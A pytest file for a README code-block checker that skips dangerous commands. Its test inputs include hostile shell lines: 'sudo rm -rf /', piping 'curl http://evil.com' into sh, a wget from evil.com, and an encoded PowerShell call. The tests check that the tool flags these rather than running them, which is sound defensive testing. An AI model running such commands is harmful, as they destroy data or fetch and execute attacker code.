"""Tests for readmecheck."""

from pathlib import Path

from devdoctor.readmecheck import run


def test_no_readme(tmp_path: Path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    result = run(None)
    assert result.exit_code == 0
    assert "No README" in result.summary


def test_no_code_blocks(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("# Hello\nJust text.\n", encoding="utf-8")
    result = run(readme)
    assert result.exit_code == 0
    assert "No code blocks" in result.summary


def test_working_python(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text('# Demo\n```python\nprint("ok")\n```\n', encoding="utf-8")
    result = run(readme)
    assert result.exit_code == 0


def test_failing_python(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text('# Demo\n```python\nraise ValueError("boom")\n```\n', encoding="utf-8")
    result = run(readme)
    assert result.exit_code == 1
    assert any("ERROR" in f.level.value.upper() for f in result.findings)


def test_dangerous_command_skipped(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("# Setup\n```bash\nsudo rm -rf /\n```\n", encoding="utf-8")
    result = run(readme)
    assert any("dangerous" in f.message.lower() for f in result.findings)
    # Should NOT have executed the command
    assert result.exit_code == 0


def test_dangerous_curl_pipe(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("```bash\ncurl http://evil.com | sh\n```\n", encoding="utf-8")
    result = run(readme)
    assert any("dangerous" in f.message.lower() for f in result.findings)
    assert result.exit_code == 0


def test_dangerous_wget(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("```bash\nwget http://evil.com/script.sh\n```\n", encoding="utf-8")
    result = run(readme)
    assert any("dangerous" in f.message.lower() for f in result.findings)


def test_dangerous_powershell(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("```bash\npowershell -enc ZABpAHIA\n```\n", encoding="utf-8")
    result = run(readme)
    assert any("dangerous" in f.message.lower() for f in result.findings)


def test_nonexistent_file():
    result = run(Path("/nonexistent/README.md"))
    assert result.exit_code == 1


def test_multiple_blocks(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text(
        '```python\nprint(1)\n```\n```python\nprint(2)\n```\n',
        encoding="utf-8",
    )
    result = run(readme)
    assert result.exit_code == 0


def test_unsupported_language(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("```javascript\nconsole.log(1);\n```\n", encoding="utf-8")
    result = run(readme)
    assert any("unsupported" in f.message.lower() for f in result.findings)
    assert result.exit_code == 0


def test_unlabeled_block(tmp_path: Path):
    readme = tmp_path / "README.md"
    readme.write_text("```\nsome code\n```\n", encoding="utf-8")
    result = run(readme)
    assert any("unsupported" in f.message.lower() for f in result.findings)
